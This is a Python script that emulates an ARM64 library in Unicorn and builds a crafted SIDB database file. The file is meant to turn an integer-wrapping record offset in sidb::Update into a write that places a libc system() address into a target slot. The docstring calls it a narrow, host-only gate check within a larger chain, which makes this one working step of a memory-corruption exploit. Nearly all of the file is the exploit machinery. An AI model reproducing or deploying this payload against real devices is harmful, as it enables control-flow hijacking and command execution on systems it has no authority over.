#!/usr/bin/env python3
"""Probe whether a nonzero SIDB record index makes sidb::Update consume a crafted
record and reach the original CreateStringRecord write geometry.

Host-only Unicorn; no VM/device/firmware writes.  This is deliberately a narrow
gate check, not a claim that the full repair chain or system() ran.
"""
import json, os, struct, sys
from pathlib import Path
HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE)); sys.dont_write_bytecode = True
import harness as H
import gen_db
from unicorn import Uc, UcError, UC_ARCH_ARM64, UC_MODE_ARM, UC_HOOK_CODE
from unicorn.arm64_const import *
from elftools.elf.elffile import ELFFile

LIB = H.LIB
DELTA = 0x61DE8000
SLOT = 0x42D4B0
POOL = 0x100000000
S = POOL + DELTA + SLOT
OFF = int(os.environ.get("UPDATE_OFF", "24"))
ROOT_IDX = int(os.environ.get("UPDATE_ROOT", "1"))
IDX = int(os.environ.get("UPDATE_IDX", "0x301"), 0)
OFFSET = DELTA + SLOT - 0x10000 - 10 - OFF
WRAP = int(os.environ.get("UPDATE_WRAP", "0"))
if WRAP:
    RECSIZE = (OFFSET + (1 << 32)) // IDX
    assert IDX * RECSIZE == OFFSET + (1 << 32)
else:
    assert OFFSET % IDX == 0
    RECSIZE = OFFSET // IDX
TARGET = POOL + 0x10000 + OFFSET  # record base; content starts at TARGET+10
ROOT_IDX = ROOT_IDX
PATH_IDX = 2
GOT_IDX = 3
SCAN_COUNT = IDX + 0x100
HINT = int(os.environ.get("UPDATE_HINT", str(IDX-1)))
ADDR = bytes.fromhex("982565f77f")  # libc system (modal libc base)

def put16(b,o,v): b[o:o+2]=struct.pack("<H",v)
def put32(b,o,v): b[o:o+4]=struct.pack("<I",v)
def rec(i): return gen_db.REC_BASE + (i*RECSIZE & 0xFFFFFFFF)
def put_string(img,i,s):
    o=rec(i); img[o]=1; put32(img,o+4,0xffffffff); put16(img,o+8,(len(s)<<1)|1)
    img[o+10:o+10+len(s)]=s; img[o+10+len(s)]=0

def build():
    img=bytearray(gen_db.FILESIZE); img[:16]=gen_db.MAGIC
    put16(img,gen_db.OFF_VER,1); put32(img,gen_db.OFF_SIZE,gen_db.FILESIZE)
    put32(img,gen_db.OFF_RECSIZE,RECSIZE); put32(img,gen_db.OFF_PAYLOAD,0x90)
    put32(img,gen_db.OFF_STRBLK,0x95); put32(img,gen_db.OFF_BINBLK,0x1000)
    put32(img,gen_db.OFF_ARRBLK,0x1000); put32(img,gen_db.OFF_COUNT,SCAN_COUNT)
    put32(img,gen_db.HINT,HINT)
    r=rec(ROOT_IDX); img[r]=0; put16(img,r+4,2); img[r+6]=8; img[r+7]=2
    put16(img,r+0xe,4); put16(img,r+0x50,0); put16(img,r+0x52,GOT_IDX)
    put16(img,r+0x54,0); put16(img,r+0x56,0); img[r+0x5c]=0
    # path field intentionally empty for this gate probe; only the got field is consumed
    # content: 26 A + / + A + A + A + address at offset 30; len 35
    got=b"A"*OFF+ADDR+b"A"*11
    assert len(got)==OFF+16 and got[OFF:OFF+5]==ADDR
    put_string(img,GOT_IDX,got)
    for i in (ROOT_IDX,GOT_IDX):
        img[gen_db.BITMAP+(i>>3)] |= 1<<(i&7)
        put16(img,rec(i)+0x90,gen_db.calc_checksum(img,rec(i),0x90)%gen_db.MOD_REC)
    assert not (img[gen_db.BITMAP+(IDX>>3)] & (1<<(IDX&7)))
    if int(os.environ.get("UPDATE_FILL", "0")):
        # first free bit is 0 (valid pool record); after Search sets it, the next
        # free bit is IDX, so Create uses the wrap-target index.
        for i in range(1, IDX):
            img[gen_db.BITMAP+(i>>3)] |= 1 << (i&7)
        img[gen_db.BITMAP] &= ~1
    for i in range(15):
        o=gen_db.BITMAP+i*0x400
        put32(img,gen_db.CHUNK_CK+4*i,gen_db.calc_checksum(img,o,0x400)%gen_db.MOD_HDR)
    for ck,st,ln in ((gen_db.CK0,0,0x3ffc),(gen_db.CK1,0x7c40,0x3bc),(gen_db.CK2,0x8000,0x3ffc),(gen_db.CK3,0xc000,0x3ffc)):
        put32(img,ck,gen_db.calc_checksum(img,st,ln)%gen_db.MOD_HDR)
    return bytes(img)

def main():
    db=build()
    print(json.dumps({"summary":"update gate probe","target":hex(TARGET),"idx":hex(IDX),
        "recsize":hex(RECSIZE),"root_index":ROOT_IDX,"root_off":hex(rec(ROOT_IDX)),
        "slot":hex(S),"off":OFF,"addr":ADDR.hex(),"count":SCAN_COUNT,"hint":HINT,
        "checksums":"filled","model_idx":gen_db.find_next_index(__import__("builtins").bytes(db),SCAN_COUNT,HINT),"bitmap_word":db[gen_db.BITMAP+((IDX-1)>>3):gen_db.BITMAP+((IDX-1)>>3)+8].hex()},indent=1))
    os.environ["TMPDIR"]=str(H.WORK); Path(H.WORK).mkdir(parents=True,exist_ok=True)
    uc=Uc(UC_ARCH_ARM64,UC_MODE_ARM)
    segs=H.load_elf(uc,LIB); und,nrel=H.apply_elf_relocs(uc,LIB)
    H.STUB_SRC["memcpy"] = """
    mov x3, x0
    mov x4, #0
1:  cmp x4, x2
    b.hs 2f
    ldrb w5, [x1, x4]
    strb w5, [x3, x4]
    add x4, x4, #1
    b 1b
2:  mov x0, x3
    ret
"""
    stubs=H.Stubs(); hp=H.setup_common(uc,stubs,db,card_image=False)
    stubs.flush(uc)
    # target page and record page (record1 is inside POOL, already mapped)
    H.probe_map(uc,TARGET)
    # g_dbStatus[1] = 3, msidconv: E -> media id 1, pseudo slot 0
    msid=0x4E77BC
    uc.mem_write(msid,b"_")
    uc.mem_write(msid+0x7c,(0x7f4d0001).to_bytes(4,"little"))
    uc.mem_write(msid+0x80,b"E")
    uc.mem_write(msid+0x80+0x7c,(0x7f4d0002).to_bytes(4,"little"))
    for i in (2,3): uc.mem_write(msid+i*0x80+0x7c,(0xffffffff).to_bytes(4,"little"))
    uc.mem_write(0x4E77A8+4,(3).to_bytes(4,"little"))
    # generic unresolved symbols -> ret0; keep memcpy/strnlen/strncpy checked stubs
    impl={"__strncpy_chk":stubs.get("strncpy_chk"),"strnlen":stubs.get("strnlen"),
          "strncpy":stubs.get("strncpy"),"memset":stubs.get("memset"),
          "memcmp":stubs.get("memcmp"),"memcpy":stubs.get("memcpy"),
          "__stack_chk_fail":stubs.get("brk"),"malloc":stubs.get("malloc",heap=hp),
          "_Znwm":stubs.get("malloc",heap=hp),"_Znam":stubs.get("malloc",heap=hp),
          "realloc":stubs.get("ret0"),"free":stubs.get("ret0")}
    bound={}
    for loc,name in sorted(und.items()):
        if name in impl:
            uc.mem_write(loc,impl[name].to_bytes(8,"little")); bound[name]=hex(loc)
        else:
            uc.mem_write(loc,stubs.get("ret0").to_bytes(8,"little"))
    stubs.flush(uc)
    for a in (0x1F0250,0x1F18C4): uc.mem_write(a,stubs.code("ret"))
    info=H.HEAP+0x30000; uc.mem_write(info,bytes(0x728))
    hits=H.HitSet(uc,[0x1EF6F0,0x210F00,0x20F900,0x1F25F0,0x1F2248,0x1F23D0,0x1F2408])
    writes=H.WriteLog(uc,TARGET-0x100,TARGET+0x100)
    geoms=[]
    def geoms_hook(u, addr, size, _):
        if addr in (0x1E9CD0, 0x1E9D08, 0x1E9D38, 0x1F23D0, 0x1F23D4, 0x1F23FC, 0x1F2408, 0x1F2414, 0x1F243C, 0x1F2474):
            geoms.append({"pc":hex(addr),"x0":hex(u.reg_read(UC_ARM64_REG_X0)),
                          "x1":hex(u.reg_read(UC_ARM64_REG_X1)),
                          "x2":hex(u.reg_read(UC_ARM64_REG_X2)),
                          "x3":hex(u.reg_read(UC_ARM64_REG_X3)),
                          "x27":hex(u.reg_read(UC_ARM64_REG_X27)),
                          "w24":hex(u.reg_read(UC_ARM64_REG_X24)&0xffffffff),
                          "x8":hex(u.reg_read(UC_ARM64_REG_X8)),"x0":hex(u.reg_read(UC_ARM64_REG_X0))})
    uc.hook_add(UC_HOOK_CODE, geoms_hook)
    def call(entry,args):
        uc.reg_write(UC_ARM64_REG_SP,H.STACK+0x80000); uc.reg_write(UC_ARM64_REG_X29,0)
        uc.reg_write(UC_ARM64_REG_LR,H.SENTINEL)
        for reg,val in zip((UC_ARM64_REG_X0,UC_ARM64_REG_X1,UC_ARM64_REG_X2,UC_ARM64_REG_X3,UC_ARM64_REG_X4,UC_ARM64_REG_X5,UC_ARM64_REG_X6,UC_ARM64_REG_X7),args):
            uc.reg_write(reg,val)
        err=None
        try: uc.emu_start(entry,H.SENTINEL,count=8_000_000)
        except UcError as e: err=str(e)
        return {"entry":hex(entry),"w0":uc.reg_read(UC_ARM64_REG_X0)&0xffffffff,
                "pc":hex(uc.reg_read(UC_ARM64_REG_PC)),"normal":uc.reg_read(UC_ARM64_REG_PC)==H.SENTINEL,"err":err}
    sel=call(0x1EF6F0,(0xffffffff,0x45020000|ROOT_IDX,info,0,0))
    selbytes=bytes(uc.mem_read(info,0x728))
    def cstr(b,o):
        try: return b[o:b.index(0,o,o+0x106)]
        except ValueError: return b[o:o+0x106]
    selinfo={"field0":struct.unpack_from("<I",selbytes,0)[0],"uniq":hex(struct.unpack_from("<I",selbytes,4)[0]),
             "d1":cstr(selbytes,0xd1).hex(),"d7":selbytes[0x1d7],"d8":cstr(selbytes,0x1d8).hex(),
             "71c":struct.unpack_from("<I",selbytes,0x71c)[0],"722":selbytes[0x722]}
    print("SELECT",json.dumps(sel),selinfo)
    upd=call(0x210F00,(0xffffffff,info,0,1))
    after=bytes(uc.mem_read(TARGET,64))
    print("UPDATE",json.dumps(upd))
    print("HITS",[hex(x) for x in hits.order])
    print("WRITES",[{"off":hex(a-TARGET),"sz":s,"v":hex(v),"pc":hex(pc)} for a,s,v,pc in writes.events])
    print("TARGET64",after.hex())
    out={"library":LIB,"db_sha256":__import__('hashlib').sha256(db).hexdigest(),
         "geometry":{"target":hex(TARGET),"slot":hex(S),"idx":hex(IDX),"recsize":hex(RECSIZE),
                     "count":SCAN_COUNT,"hint":HINT,"root_index":ROOT_IDX,"off":OFF,"addr":ADDR.hex()},
         "select":sel,"select_info":selinfo,"update":upd,"hits":[hex(x) for x in hits.order],
         "writes":[{"offset":hex(a-TARGET),"size":s,"value":hex(v),"pc":hex(pc)} for a,s,v,pc in writes.events],
         "target64":after.hex(),"geoms":geoms,"bound":bound,"unresolved":len(und)}
    p=HERE/"logs"/os.environ.get("UPDATE_LOG","update_route.json"); p.parent.mkdir(exist_ok=True)
    p.write_text(json.dumps(out,indent=1)+"\n"); print("evidence",p,p.stat().st_size)
if __name__=="__main__": main()
